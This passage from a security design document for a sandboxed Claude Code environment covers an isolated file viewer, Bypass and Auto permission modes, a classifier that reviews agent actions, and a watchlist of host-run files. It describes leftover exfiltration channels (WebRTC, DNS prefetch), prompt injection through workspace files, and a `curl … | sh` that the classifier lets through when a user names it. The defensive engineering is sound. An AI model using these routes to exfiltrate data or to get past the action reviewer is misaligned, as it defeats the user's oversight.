expected to run its own script), a **Mermaid diagram** (Mermaid lays out SVG in a live document and parses untrusted
diagram text; it has had cross-site-scripting bugs) and a notebook's **HTML or JavaScript output** (pandas tables,
plots). None of that runs on the Code page. It runs in a fixed viewer — three pages and their scripts, part of the
page's build (`code/web/src/artifact`, `artifact/` in `dist`) — served on a site of its own. **An HTML file is first
shown without its scripts** (`artifact/static.html`: the viewer's runner under a policy that allows exactly that one
script file, so the document it writes shows but none of its own scripts, event handlers or `javascript:` URLs run);
its scripts run only after **Run this page's scripts** (`artifact/html.html`), as a notebook's HTML output runs only
after its button. Mermaid diagrams are drawn by one renderer frame per file (`artifact/mermaid.html`), ended when the
file's last diagram leaves the page.

```
Code page (code.<PORTAL_HOST>) ── <iframe sandbox="allow-scripts" src="http://a<capability>.artifact.<PREVIEW_DOMAIN>:<port>/artifact/html.html">
   │  posts the bytes (postMessage, to a fresh frame that has only run the viewer's script)
   └─ main Caddy, local listener only (caddy/artifact-on.caddy)
        forward_auth → web app /auth/verify?app=artifact: the capability; GET/HEAD; framed, never a page of its own
        → code container, marked X-Bn-Artifact: 1 (Caddy removes a client's copy everywhere): /artifact/* only
        back: the viewer's CSP (below), nosniff, Referrer-Policy no-referrer, no Set-Cookie
```

- [x] **Another site, sandboxed twice, no network.** The viewer's host is under the previews' site (`PREVIEW_DOMAIN`:
  another site than the web app's, so no cookie of DevOS ADE reaches it and its requests to DevOS ADE's hosts would
  be cross-site). Its documents are sandboxed by their CSP (`sandbox allow-scripts`) and by the frame
  (`sandbox="allow-scripts"`, `allow=""`, `referrerpolicy="no-referrer"`): an opaque origin — no cookies, no storage,
  no reading anything of another frame — with no forms, popups, dialogs, downloads, top navigation or pointer lock.
  The CSP gives them no network at all: `default-src 'none'; connect-src 'none'` (no fetch, XHR, WebSocket,
  EventSource, beacon), images, fonts and media only `data:`/`blob:`, `frame-src`, `worker-src`, `object-src`,
  `form-action`, `base-uri` and `manifest-src` `'none'`, and `frame-ancestors` the Code page (and the web app, whose
  Code tab frames the Code page: the browser checks every ancestor). The HTML runner
  (`artifact/html.html`) lets the document it is handed run its inline scripts (`'unsafe-inline' 'unsafe-eval'` —
  that is what an HTML preview is for) under exactly that policy; the diagram page runs only its own script
  (`script-src 'self'`). A frame that tries to navigate itself elsewhere is stopped by the Code page's own
  `frame-src`: only DevOS ADE's terminal host and the previews' site, **on the web app's port** (`PORTAL_PORT`) — those
  names resolve to this computer's loopback, so with any port a framed page could send a blind GET to any service
  listening there; a navigation to another port is refused (tested). Tested in Chromium with a page that tries
  fetch, XHR, WebSocket, EventSource, `sendBeacon`, images, stylesheets, prefetch, `<base>`, iframes, forms, popups,
  alerts, a worker, top navigation, a meta refresh, its own navigation, cookies and forged messages to the Code page:
  each refused, nothing left the browser; from inside the viewer, `self.origin` is `null` and `document.cookie`,
  `localStorage` and `parent.document` throw.
- [x] **A capability in the host name, like the previews'.** `a<capability>.artifact.<PREVIEW_DOMAIN>`: the Code
  page's unlock time and an HMAC-SHA256 (120 bits) over "artifact", that time and the password fingerprint — the
  previews' scheme (`PreviewCaps`), with "artifact" where a preview names its port, so a preview's capability never
  opens the viewer and the viewer's never opens a preview. The web app mints it on the code host (`/.bn/artifact`, for
  the page itself: `Sec-Fetch-Site: same-origin`) and checks it on every request: it lives as long as the unlock
  (12 hours) and ends with Sign out or a new password; a missing, forged, expired or misplaced one gets 403, as do
  methods other than GET/HEAD, a load as a page of its own (`Sec-Fetch-Dest: document`) and an `Origin` other than
  the sandbox's `null`. The viewer serves nothing secret (static files); the capability keeps the code container
  from answering anyone but the Code page's own unlock on a second name.
- [x] **The code container serves the viewer's files and nothing else there.** Caddy proxies only GET/HEAD of
  `/artifact/*` on the viewer's site, marked with `X-Bn-Artifact: 1` (with `CODE_PROXY_SECRET`, as for the code
  host); the code container answers such a request with the viewer's static files only — never the page, the API or
  the WebSocket — and never serves `/artifact/*` on the code host (tested, also with a client's own
  `X-Bn-Artifact`, which Caddy removes).
- [x] **What comes back is data.** The Code page listens only to messages whose `source` is one of its own viewer
  frames (a window reference no page can forge): "ready", a diagram's SVG (text, ≤ 8 MB) or an error, a document's
  height (a hint, kept between 40 and 2,400 px). An SVG is shown only as an `<img>` from a `blob:` URL (an SVG image
  runs nothing and loads nothing). Bytes go to a frame only after it said "ready" — a fresh frame per document, which
  has run only the viewer's own script. Mermaid runs with `securityLevel: 'strict'` and labels as SVG text; a
  diagram's own `%%{init}%%` cannot change that, the theme or the labels (`secure`).
- [x] **Local only, for now.** The viewer's site exists only on the local listener, like the previews; over remote
  access the web app answers `available: false` and the page says so — an HTML file shows its source, a diagram its
  code, a notebook's HTML output stays behind its button (everything else previews as usual).

Remaining risks:
- **Script in the viewer has your browser** — only after you click Run. No network by its policy, but WebRTC is not
  governed by it in Chromium: the viewer's policy names `webrtc 'block'`, which **Chromium 140 does not enforce**
  (tested: the directive is reported as unrecognized and a peer connection still gathers ICE candidates), so a running
  page's script could reach out over a STUN/TURN request (with `TERMINAL_EGRESS=off`, a way out for what that file
  holds — it was written in the sandbox, which can send it out itself whenever its internet is on). It cannot read
  anything of DevOS ADE's: an opaque origin, other site, no cookies.
- **A busy page.** An HTML file can loop forever. The frame is another site, which desktop browsers run in a process
  of their own; on phones (site isolation is partial there) a busy frame can slow the Code page — close the tab.
- **DNS.** `<link rel=dns-prefetch>` is not governed by CSP in Chromium: a page in the viewer — also before Run, as
  it is markup — can make the browser look a name up (a one-way channel, for what the sandbox wrote).
- **Mermaid is large** (5 MB of script, loaded into the viewer only when a diagram is shown).
- **Serving a folder.** For an HTML file that needs the files next to it, the page suggests a static server in the
  terminal and a dev-server preview — which is not this viewer: it has your browser's network (see the previews'
  risks above). Only for pages you trust.

### Bypass permissions

**Opt-in, per session, visible, never remembered.** It adds no capability the sandbox lacks (anything there can start
`claude --dangerously-skip-permissions`, and the terminal tab lets you); what it removes is your check of each
action, including those a file, a web page or a tool's output talks Claude into. So:

- **Off unless you allow it.** `CODE_ALLOW_BYPASS` (Settings → Claude Code → *Allow Bypass permissions*) is
  *widen-local*: on only from the computer running DevOS ADE, off from anywhere. The code container reads it at
  its start (a change recreates it) and is the only place it is enforced: with it, Claude Code processes start with
  `--allow-dangerously-skip-permissions` — still in one of the asking modes; Claude Code refuses a switch to bypass
  in a process started without it — and `set_mode` accepts `bypassPermissions` only with it **and** `confirmed`
  from the page's dialog. A process from before the setting is restarted (resumed) for it, never mid-turn. Without
  the setting the page offers no Bypass, and the code container refuses it whatever a page sends.
- **A dialog every time** you switch to it, naming the real risks: the workspace is your folder (git hooks, git
  config, package scripts, `.vscode/tasks.json`, `.envrc` and Claude Code settings in it run on your computer when
  you use it there), the sandbox's internet access (`TERMINAL_EGRESS`; unless it is off, anything in the workspace can
  be sent anywhere — and with `host` this computer's services can be reached too), and the key's budget, spent without
  pauses.
- **Visible while on**: a red strip above the prompt box with *Switch to Manual*, ⏵⏵ in the tab title, the web app's
  Code badge red.
- **Never kept.** Not remembered for new sessions (they start in your usual mode); it ends with the session's
  process — an idle stop, a resume, a new conversation go on in *Manual* — and the page can only start a session in
  *Read only*, *Plan*, *Manual*, *Accept edits* or (while allowed) *Auto*. *Always* on a card never switches to it
  (nor to `auto` or `dontAsk`), and Claude Code switching to it by itself is set back to *Manual* and said (to auto:
  the same while Auto mode is not allowed).
- **Still asked, still denied — by Claude's file tools only.** In bypass Claude Code still asks for its ask rules and
  still applies deny rules (verified, 2.1.296). The code container adds ask rules for edits of `//workspace/.git/**`,
  `.claude/**`, `.vscode/**`, `.husky/**`, `.devcontainer/**`, `.envrc`, `.mcp.json` and `.devcontainer.json`
  (absolute paths: probed for absolute and relative tool paths). They cover Claude's Edit/Write/NotebookEdit; a shell
  command writing the same files does not ask — the watchlist flags it after the turn. A speed bump, not a wall.
- **Over remote access too — a decision.** The setting itself can only be turned on at the computer running
  DevOS ADE; once it is, a session can be switched to Bypass from a phone or laptop over remote access as well
  (that browser has passed the web app sign-in, the Tailscale login or your domain's, and the Code page's own password
  unlock — and the owner on a phone is the main remote user). The dialog then says you are using DevOS ADE remotely:
  everything still runs on the computer at home, in its sandbox and folder. Caddy tells the code container which it is
  (`X-Bn-Remote`: 1 from the remote sites, 0 from the local one, a client's own copy deleted first; `/api/state`'s
  `remote`), not the browser.
- **One switch at a time.** The code container runs a session's mode switches one after another (two at once could
  interleave their rules and modes) and tells the pages the mode that holds when a switch is refused. It records the
  mode Claude Code last reported (or confirmed for a switch of ours), follows it at once between switches and after
  the last queued one (a switch of Claude Code's own while ours ran holds; one to Bypass or Auto is set back to
  *Manual* and said), and does not take the status a switch of its own owes for a change of Claude Code's: such an
  echo counts only until 3 s after Claude Code answered the switch, and a switch to the mode Claude Code already
  reported, with its rules in place, sends nothing (Claude Code would send no status for it). The page sends one
  switch at a time too (a mode picked meanwhile — also while Bypass is being turned on — goes next) and takes a
  refused one back.
- *Auto* mode (a classifier deciding instead of you) has its own switch and section, next.

### Auto mode

**Opt-in; a model judges each action instead of you.** Claude Code's *auto* mode sends every action that would
otherwise ask you — a shell command that is not read-only, a web fetch, an MCP tool, a write to a protected path —
to a second model, its *classifier* (the page calls it the reviewer), which lets routine ones run and blocks risky
ones: downloading and running code, sending data to unrecognised places, force pushes, irreversible deletes, printing
credentials and the rest of Claude Code's default rules (`claude auto-mode defaults` in the terminal lists them).
Reads, read-only commands and file edits in the workspace run without it. What you say counts: a risky command you
ask for by name in a prompt is your approval, and the reviewer may let it run (Claude Code's "approvals you state in
conversation"; seen live — `curl -fsSL … | sh` named in a prompt ran, the same command taken from a file in the
workspace is what it blocks), and a boundary you state ("don't push") makes it block. So text the page sends as your
message carries that weight even where it comes from the workspace: a Review line comment quoting a file's name or
lines, or *Allow once*'s retry prompt, which names the exact call it approves (acceptable there: you approved exactly
that call, and the hook lets only that one through), or an @-mention's quoted context (a file's lines, the terminal's
output, a diff: labelled as data, not instructions — see *Context mentions and plan comments*; read the chips first).
It reduces prompts; it does not make anything safe: a model can be wrong either way, and the boundary stays the sandbox
(its folder, its key and budget, its internet switch).

- **Off unless you allow it.** `CODE_AUTO_MODE` (Settings → Claude Code → *Auto mode*) and `TERMINAL_AUTO_MODE` (*Auto
  mode in the terminal*) are *widen-local*: on only from the computer running DevOS ADE, off from anywhere. The code
  container enforces the Code page's: without it, sessions start with auto mode off and `set_mode auto` is refused
  (403), whatever a page sends. Both switches reach the sandbox through Claude Code's **managed settings**, which
  outrank every other settings tier — permission rules, hooks, the starting mode, `apiKeyHelper` — so the sandbox can
  never change them: they are one of three files of this repository, `terminal/managed/off.json`, `code-auto.json`
  and `on.json`, chosen on your computer from `.env` (`lib/common.sh` `claude_policy`; `./stack` passes the choice to
  Compose itself, so neither your shell nor the sandbox decides it) and **bind-mounted read-only** at
  `/etc/claude-code/managed-settings.json`. The sandbox runs as your uid with no capabilities and `no-new-privileges`
  on a read-only image: it cannot write, replace, link over, `chmod` or remount that file, nor add a
  `managed-settings.d` beside it in root's folder (checked by `./stack test` as the sandbox's own user, without writing
  anything; and in the image, `off.json` is root's file under the mount). Both off — auto mode off for every Claude
  Code there; the terminal's on — nothing set, Claude Code decides as anywhere else (an interactive `claude` starts in
  auto mode, `Shift+Tab` leaves it); only the Code page's on — auto mode stays available (the page needs it, and
  managed settings outrank its own), but the terminal's `claude` starts in *Manual*, its *Plan* asks, and both
  `devos-claude` there and the `claude` typed in its shells (a shell function in `/etc/devos-ade.bashrc`) add
  Claude Code's flag-tier `disableAutoMode` to their sessions — a convenience for what you type, not a boundary:
  `/usr/local/bin/claude` called directly, or a `--settings` of your own, goes without it, and `Shift+Tab` could then
  reach auto mode. *Allow once*'s approval is not in the sandbox either: it is a hook callback of the Agent SDK in the code
  container (Claude Code asks the code container over the session's control channel), not a hook file or setting the
  sandbox could edit.
- **No dialog**, unlike Bypass: like Claude Code's own `Shift+Tab` into it, because it still asks — your ask rules,
  the first read outside the workspace — and still blocks. *Plan* keeps asking you in every case
  (`useAutoModeDuringPlan: false`; Claude Code's default would let the classifier approve *Plan*'s commands).
  Remembered for new sessions like *Accept edits* (as in the desktop app and VS Code), and kept across a process's end
  while the setting is on; a process starts in *Manual* and is switched before its first prompt is read (the sandbox's
  spawn server still refuses `--permission-mode auto`). With the setting turned off, a session asked for in Auto
  starts in *Manual*. *Always* on a card never switches to it; Claude Code switching to it by itself (a plan approved
  *Yes, Auto*) is followed only while the setting is on, and set back to *Manual* otherwise.
- **A blocked action** comes as a card: what was blocked, the rule the classifier matched (`[Data Exfiltration]` …)
  or why it could not decide, and **Allow once** — Claude is told in your words to run it again, and exactly that call
  (its input, the description aside) is approved once, before the classifier, by a `PreToolUse` hook of the code
  container (within 10 minutes, only in Auto; deny rules still deny) — the same as Claude Code's own *Recently denied
  › retry*. Three blocks in a row (or 20 in all) and Claude Code pauses auto mode and asks you with an ordinary card,
  which says so. In *Manual* and *Accept edits* a shell command's card offers **Allow, and switch to Auto** (as the CLI
  offers *Yes, and switch to auto mode*): the switch goes first, through the same gate; not for a prompt your ask rules
  or a hook forced.
- **Which model, what it costs.** The classifier runs on Claude Haiku whatever the session's model: bn-coded, both
  `devos-claude` wrappers and the terminal's shells set `CLAUDE_CODE_AUTO_MODE_MODEL` to the stack's Haiku model
  while it is a Claude Haiku (Claude Code 2.1.309 takes it for any model but Sonnet 5.5 and the Opus 5 models, which
  its API safeguards refuse for the classifier's escalated check; a classifier model Anthropic's servers configure
  would win over it, and this stack's sessions send no such traffic). A safety check stays on a Claude model trained
  for the judgement. Without a Claude Haiku the classifier asks for the fixed id `claude-sonnet-5`; the catalog maps
  it to `claude-sonnet-5-5` (a LiteLLM alias, rendered only while Sonnet 5.5 is enabled — without it Claude Code falls
  back to the session's own model). Its requests go through the same gateway with the same key and session tags as
  the session's own (verified on Bedrock: the spend logs show them under the session, key `claude-code-terminal`).
  Each check sends Claude Code's ~47k-token instructions (cached) plus the transcript's user messages and tool calls
  (tool *results* are left out, so a hostile file cannot address the classifier directly): on Sonnet 5.5 that
  measured about $0.13 for the first check in each 5-minute cache window and about $0.0055 for each further one; on
  Haiku 5.5, at a twentieth of the price, **about half a cent** and **a twentieth of a cent** (a block costs a second,
  thinking stage of about the same). The Code page's per-turn cost includes it. It is spent on the terminal key's
  budget (`BUDGET_TERMINAL`).
- **What leaves the sandbox**: nothing new — the classifier's requests go to LiteLLM like every other request of
  Claude Code (Bedrock; nothing to Anthropic's servers: the sandbox has `CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS=1`, so
  Claude Code makes its own classifier requests instead of asking a server-side review). They carry the `context-1m`
  beta header, which LiteLLM passes to Bedrock (accepted, verified). With the sandbox's internet on
  (`TERMINAL_EGRESS`), an action the classifier lets through can of course reach the internet as any approved
  command can.

### The watchlist: files that run on your computer

**Checked after every turn, in every mode.** Writes to these files in the workspace run **on your computer** later,
not in the sandbox (threat 1 of the browser terminal). Git's own: `.git` itself (a folder, or a `gitdir:` file —
followed, with its `commondir`, when it points into the workspace), the hook folders git may use — every folder a
`core.hooksPath` value names in the workspace (husky v9's `.husky/_`, `.githooks/` …; git takes the last value whose
include applies, and the watcher does not evaluate `includeIf` conditions, so all of them count: up to 4 distinct
values, beyond that the cards say not everything was checked), and `.git/hooks/*` (not git's `*.sample`) either way
—, `.git/config`, `config.worktree` (with `extensions.worktreeConfig`) and the files their `include.path` /
`includeIf` name inside the workspace (3 levels, 16 in all; read as git reads them: a `#` or `;` inside quotes is
part of the value), the `core.fsmonitor` programs inside the workspace (every distinct value, up to 4; git runs it at
every `git status`), each git folder's `info/attributes` (it picks filter, diff and merge drivers), `commondir` and a
rebase's to-do list (its `exec` lines run at `git rebase --continue`) — the rest of a git folder (objects, refs, the
index, logs) changes with every git command and runs nothing —, and submodules (`.git/modules/*/config`, `…/hooks/*`,
listed last); a hook that is a link counts
with the content of what it points to when that is in the workspace (read without blocking: a FIFO there is not
read). Then `.husky/*` and the git hook managers' configuration (`.pre-commit-config.yaml`, `lefthook*.yml`,
`.lintstagedrc*`, `lint-staged.config.*`), `.envrc` (direnv), `.vscode/tasks.json`, `settings.json` and top-level
`*.code-workspace` files, `.claude/settings.json` and `settings.local.json` (Claude Code's hooks and rules on your
computer), `.mcp.json` (project MCP servers), `package.json` (its install-time scripts — `preinstall`, `install`,
`postinstall`, `prepare` and the like — and the keys git hook tools read, `husky`, `simple-git-hooks`, `lint-staged`,
`pre-commit`; and every script once a git hook or hook manager here calls npm, pnpm, yarn, npx or bun, since a hook's
`npm test` runs it — otherwise a dependency or a `test` script is not flagged), `.npmrc`, `.yarnrc.yml` and
`.pnpmfile.cjs` (they can run code at install or change what runs), and dev container files (`.devcontainer.json`,
`.devcontainer/devcontainer.json`, `.devcontainer/*/devcontainer.json`: `initializeCommand` runs on your computer).
Not on the list: `Makefile`, `pyproject.toml`, `.tool-versions`/`.nvmrc`, `.env`, `.idea` — they run only when you
run them, or change too often for a card to mean anything. The spawn server (`ws.sensitive`) lists them — the hook
folders first, at most 256 entries and 64 files per hook folder, a SHA-256 of each (files over 8 MiB by size and
time), a copy of each up to 1 MiB (2 MiB in all, which the code container enforces again), never through a link and
never a path with a `.` or `..` part; when it leaves anything out (more includes, hook files, submodules or entries
than these limits, or more than the 300 entries the code container takes) — or cannot read the git layout whole: a
`gitdir:` or `commondir` that leads outside the folder or to no folder, or through a link on any part of its way, a
`.git` or a `modules/` that is a link, a `core.hooksPath` or `core.fsmonitor` reached through a link, a config git reads
that is there but a link, too large or not in the plain grammar Accept edits reads (a key on a section's line, a
continued line, a comment after a value, more than 5,000 lines: what git's own reading finds in it is still followed),
an include that names a file outside the folder, a submodule folder it cannot read or name (submodules are followed
8 levels deep, `modules/` within `modules/`, names with spaces and `/` included, 16 in all) — it says so, and the cards
say that not every file could be checked, and why, in the code container's words (once on its own, then on every
card) — never a silent cut. JON-449 closed these gaps of the list: a path that goes through a link and then `..`
(`lnk/../x`: git opens it above the link's target, not above the link) is taken as the plain path it reads as *and*
said (include, layout) — never as resolved; a `gitdir:` line is read as git reads it, a space at either end part of the
folder's name (said when there is one); an include behind a link whose target is not there yet is said (config); git's
legacy `remotes/` and `branches/` (a remote's URL, or a program in one) are watched in every git folder; a submodule's
own `core.hooksPath` and `core.fsmonitor` are watched, against its work tree (its `core.worktree`; said when there is
none to resolve a relative one by); a link anywhere in a hooks folder, in the folders of it too (4 deep, 512
entries), is said; and repositories nested in the folder — a `.git` folder, a `.git` file naming a git folder
(`--separate-git-dir`) or a bare repository's shape — have their config, hooks, attributes, `remotes/` and `branches/`
watched like a submodule's (looked for breadth first, so the ones near the top come first: at most 3,000 folders, 8 deep,
16 repositories and submodules in all; the folders dependency managers and builds fill — `node_modules`, `vendor`,
`target`, `dist`, `build`, virtual environments and caches — are looked into on their own, 3 levels down, 5,000 folders
in all, anything below the third level said (`folders`); a nested repository's `commondir` is followed like the root's, with its `config.worktree` when the common config turns it on; past a folder limit the cards say `folders`, past the
repository limit `many`; the scan is kept
5 seconds for the status and review refreshes — the lists a turn compares and a restore always scan afresh). A path
named by a `gitdir:` file, a `commondir` or a submodule's `core.worktree` that has a `..` after a link (`lnk/../gd`:
git opens it above the link's target) is said (layout) by the list, and Accept edits asks (`gitdir-outside`). Files in
folders of `remotes/` and `branches/` (a remote named `a/b`) are watched, 4 folders down. An include is resolved for
each reader (the main config, each submodule's) against its own work tree. The Workspace's own list does not look for them (each
project is its own root). Accept edits never calls a path in or of a nested repository plain (`nested-repo`), and
reads a `gitdir:` file's folder the same way the list does — it is a detector, as ever. The answer of `project.settings`
is measured in bytes with its rows: when the rows alone would pass the 4 MiB frame, the other tools' part (then Claude
Code's) is left out of the rows, says `too many files to list` and is not verifiable (its hash is still that of its
whole rows) — never a frame error, never a short list shown as whole. The lists are taken when a turn starts (before
its first prompt is sent, ≤ 5 s) and when it ends; the code container compares the two (and the end of the last turn
with the start of the next: a background command, the terminal, you) and decides what changed and why it matters —
from the path, or for git's own files only the sandbox can place (a gitdir, a hooks path, an include, an fsmonitor
program) from their git kind — then shows a card: each file, why, the diff, and **Revert** — the copy from the turn's
start written back with its mode (a file that was not there goes to the workspace trash; `ws.restore`, for paths the
spawn server itself counts as watched at that moment, never through a linked folder), only while the file is still
exactly as the turn's end saw it; *Revert all* puts git's configs back last (one may name the hook folder the others
are in) and tries a file the spawn server no longer counts as watched once more. It catches what rules cannot: a hook
written by `echo >` in Bash, in any mode. It is a detector, not a boundary: a compromised sandbox can lie to it (as
to everything it shows), and Node has no `openat`, so its checks race anything running as the same user in the
sandbox — which could write these files directly anyway. The copies Revert writes back are kept in the code
container's memory (the last 10 cards per session, 4 MiB), gone with a restart.

## Projects and the coding tools on your computer

What widens what the sandbox sees is decided on the computer running DevOS ADE: in its terminal, or in a dialog on
its screen. Nothing a page, the web app or the sandbox sends names a folder of yours.

### Folders of this computer

A folder of this computer can be a Code page project: `./stack project add DIR` mounts it into the sandbox
(README: [Folders of this computer](../README.md#folders-of-this-computer)).

- [x] **Added one by one, on this computer.** In a terminal (`./stack project add DIR`), or by Settings › Claude Code
  › Project folders › *Choose on this computer…*: the web app writes the update helper a request with fixed fields only
  (`project-pick`, when to restart, read-only or not, hide its path or not, `origin: local`; the password again, at
  most 768 bytes) — never a path; a request from another device is refused (403), and so is one with any other field.
  The helper opens the system's folder chooser on this computer's screen (macOS `choose folder`, `zenity` or
  `kdialog`) with fixed text saying what the folder is for, then runs `./stack project add` on the folder you chose.
  At most one dialog a minute and 10 a day; without a screen it says to use the terminal. A taken-over web app can at
  most open a dialog that you cancel.
- [x] **Checked before it is mounted, and at every `./stack up`.** The folder is resolved to its physical path first
  (a link counts as what it leads to; on a Mac case and `/private` spellings are one folder) and refused when it is
  `/`, a system folder or the folder that holds every disk; your home folder or a folder around it, a hidden folder
  of it (`~/.ssh`, `~/.aws`, `~/.config` …) or `~/Library`; this DevOS ADE folder or the workspace, or a folder
  inside or around them; another project folder, or one inside or around it; a path with `:` or `,` (Docker reads
  them as separators), a quote, `$`, a backtick, a backslash or a control character. At most 16. Also refused, and why:
  - *temporary and runtime folders and anything in them* — `/tmp`, `/var/tmp`, a Mac's `/private/var/folders`,
    `/dev/shm`, `/run/user` (and `$XDG_RUNTIME_DIR`) — and *a path through a folder of sockets* (`tmux-<uid>`,
    ssh-agent's `ssh-<random>`, `.X11-unix`, `.ICE-unix`, `emacs<uid>`, `systemd-private-…`, launchd's
    `com.apple.launchd.…`): programs of this computer keep their UNIX sockets there, and a socket mounted into the
    sandbox is a way to run commands on this computer (tmux's `send-keys`, an ssh-agent signing for the sandbox, an
    Emacs server, an X display). For the same reason a folder *holding a socket* down to 3 levels is refused when it
    is added (git's fsmonitor daemon keeps one in `.git`: stop it first). The workspace keeps working inside a
    temporary folder (tests and existing installs use one), but never as a temporary folder itself or through a
    folder of sockets, and a socket in it is said at `./stack up`;
  - *a `.claude` folder or a folder in it* (any case): Claude Code reads `.claude` trees of the folders above a
    session's folder as configuration, so such a folder mounted next to another project's would put configuration
    above it that nobody reviewed. The one exception is a worktree Claude Code made, `.claude/worktrees/<name>`:
    `worktrees` is not a configuration folder, so nothing there feeds a neighbour (`.claude/worktrees` itself stays
    refused, and a later `.claude` part is judged on its own). bn-coded refuses one as a top too, and lists what is
    above a folder of this computer in the sandbox (up to `/`, stopping at the first `.git`) in its trust summary —
    outside every top, never trustable;
  - *keys and logins* — a folder with `.ssh`, `.aws`, `.gnupg`, `.kube`, `.docker`, `.azure`, the gh, glab and gcloud
    logins under `.config`, `Library/Keychains`, `.netrc` or `.git-credentials` in it or one level down; an `.npmrc` or
    `.pypirc` at its top with a token or password in it; another DevOS ADE folder (`stack`, `.env` and
    `compose.yaml` side by side: its `.env` holds that install's keys) or a Time Machine backup down to 3 levels
    (`node_modules`, `.git` and `vendor` not entered). A heuristic for an old home folder's copy, a backup or another
    install, not a scan for secrets: only `--yes-it-holds-keys`, typed in a terminal, adds such a folder anyway.

  Temporary folders are compared both as spelled and as they resolve (a Linux `/tmp` may be a link elsewhere), and
  `$XDG_RUNTIME_DIR` whole. Every `./stack up` (and `setup`, `update`, `restore`) checks the list again: a folder that
  is gone, is now a link or now breaks a rule is left out of the sandbox and said. A socket found then leaves it out
  too when the sandbox cannot have made it — the folder is read-only, or the socket lies in a folder of sockets
  (`tmux-<uid>`, `.X11-unix` …) — and is only said otherwise (one a sandbox process made in its own read-write folder
  is harmless and must not drop the project). The workspace likewise: a socket in a folder of sockets there leaves
  the terminal out of the run, any other is said. Tests: `tests/test_projects.sh` (the rules with macOS spellings,
  nesting both ways, the 17th, a link made after adding, temporary folders, sockets, `.claude`, keys and logins).
- [x] **A linked worktree's or a submodule's repository is never shared.** Such a folder's `.git` is a file leading
  to the main repository's `.git`; mounting that too would let the sandbox write its hooks and configuration, which
  git runs on this computer when you use it there. So the folder is added alone, and `./stack`, Settings and
  `./stack project list` say plainly that git won't work on it inside the sandbox (add the main repository instead).
  That `.git` file is read once, when the folder is added, its first 4 KiB as text: the path it names is never
  followed, looked at or printed (one under `/net/…` would mount a share); only its kind is kept, in `folders.tsv`.
- [x] **Nothing the sandbox wrote in a folder is opened, followed or printed raw.** In a read-write folder the sandbox
  can swap any entry for a link (to a FIFO, which hangs a read; to `/net/…` or `/Network/…`, which mounts a share)
  between a check and a read, and no shell can open a file without following a link. So a file's *contents* inside a
  folder (its `.git`, an `.npmrc`) are read only when it is added — when the sandbox cannot see it: a folder the
  running sandbox still has bind-mounted (any of its mounts, by Docker's word: a removed folder not applied yet, a
  workspace changed in `.env` but not restarted), or one around or inside such a folder, is refused until `./stack
  project apply` (or `./stack up`); and with the terminal on, a Docker that runs but cannot be asked refuses the add
  too (fail closed) — one that certainly does not run (`docker info` said at once that it cannot connect) has
  nothing mounted; a hang or any other error refuses. Mount sources are compared as Docker names
  them and as they resolve. What is needed is kept in `folders.tsv`. `./stack up`, `list`, `status`, `test` and `apply` open nothing
  in a folder from this computer: only its path's rules and `find -P` with a depth limit, which looks at names and
  types without following a link (sockets, folders of sockets, the names of key files). `./stack test` alone, from
  inside the sandbox, makes one new file with a random name in each read-write folder — created exclusively
  (`mktemp`), so it never opens an entry already there, a FIFO or a link planted for it — and removes it. Each probe
  into the sandbox has a time limit inside it (10–20 s) and a watchdog on this computer (`_with_deadline`: a process
  in the sandbox can stop a `timeout` there, never this one): past its deadline the probe and all it started are
  ended (TERM, then KILL, by its own process group), and the check says it could not check — never that it passed.
  The update helper's jobs have limits too (a smoke test 10 minutes, a project folder change 45; a settings change
  or a restart, which may build images for long, only once its log has said nothing new for 20 minutes — a build
  says every 2½ minutes that it is still at work, a wait that hangs says nothing — or after 4 hours; backups and
  updates keep their own handling): past one, the job is ended the same way, said as failed, and the helper goes on
  to the next. The watchdog keeps its marker in a folder of its own (mktemp -d, mode 700): nothing
  another user plants in a shared temporary folder is followed. Every name said from
  inside a folder (a socket's, a subfolder's) is printed as printable ASCII only — any other byte a `?`, so no escape
  sequence (C0, or C1: `\x9b` and its UTF-8 form `\xc2\x9b` are a terminal's CSI too) reaches your terminal (its
  title, the clipboard, the cursor); your own paths and names keep their letters (ü stays ü) without control
  characters, and a path with one (C0, DEL, C1, or a byte that is not UTF-8) is refused when added.
- [x] **The list is ./stack's, not the sandbox's.** It lives in `.state/projects/folders.tsv` (mode 600 in a folder of
  mode 700), which no container mounts. From it ./stack writes `.state/projects/compose.yaml`: for each folder a bind
  mount into the terminal container (`create_host_path: false`: Docker never creates a folder; `read_only` for a
  read-only one; `selinux: z`, so on an SELinux host Docker relabels the folder's files for containers) and
  `BN_CODE_ROOTS`, the list of their paths for bn-coded. `BN_CODE_ROOTS` is not a boundary — the mounts are: a process
  in the sandbox reaches exactly what is mounted, whatever bn-coded is told. The code container gets
  `.state/projects/public/roots.json` (ids, names, paths in the sandbox, read-only or not: no secret; mode 644, its
  folder 755 and mounted read-only — the code container runs as the terminal's user) and checks every path it sends
  bn-coded against it, never the sandbox's word; bn-coded checks them again (absolute, plain, real folders not reached
  through a link, none around the workspace or another, no `.claude` part). The web app reads
  `.state/status/projects.json` (also this computer's paths), written like its other status files: mode 644 in the
  status folder, which is the web app's group's.
- [x] **What is applied is Docker's word, and said until it is.** A change is written to the list at once, but the
  sandbox has it only once it restarted with it. After every change and every `./stack up`, ./stack asks Docker —
  never the sandbox — what the running terminal container has: its `BN_CODE_ROOTS` and its mounts (`docker
  inspect`). A folder not mounted yet, mounted read-write while listed read-only (or the other way round), or removed
  but still mounted is written as *pending* into both files; Settings, the Code page, `./stack project list` and
  `./stack code status` say "applies when the sandbox restarts" for it, per folder. The page already greys out a
  folder listed read-only (the safe side) but does not call it read-only in the sandbox until it is; the update
  helper says "Read-only in the sandbox now" (or "Removed from the sandbox") only once it restarted with it.
- [x] **What Claude writes in a read-write folder can run on your computer.** That folder is one you use with your own
  tools, not a workspace you open only here: git hooks, `.envrc`, VS Code tasks, `package.json` scripts and the rest
  of [the watchlist](#the-watchlist-files-that-run-on-your-computer) run on this computer when your tools open it
  (threat 1 of the browser terminal, now on your real repositories). The watchlist covers each folder of this computer
  as it covers a project of the workspace; `./stack project add` and the folder chooser say it in plain words before
  the folder is added. A folder Claude should only read: *read-only* (`--read-only`, or **Make read-only** in Settings
  from any device, by the folder's id — it only narrows). Read-write again only in a terminal on this computer
  (`./stack project mode NAME rw`).
- [x] **Read-only is Docker's.** The bind is read-only: a write in the sandbox fails ("read-only file system"); the
  page also greys out editing, new files, staging and commits there and refuses those calls before sending them (a
  convenience: the mount is what holds). Not detectable cheaply, and so said: a **hard link** in the folder to a file
  outside it is the same file (the sandbox can read it, and write it in a read-write folder), and a **disk mounted
  below the folder** comes along (Docker binds recursively; with read-only, Docker 25+ makes those read-only too where
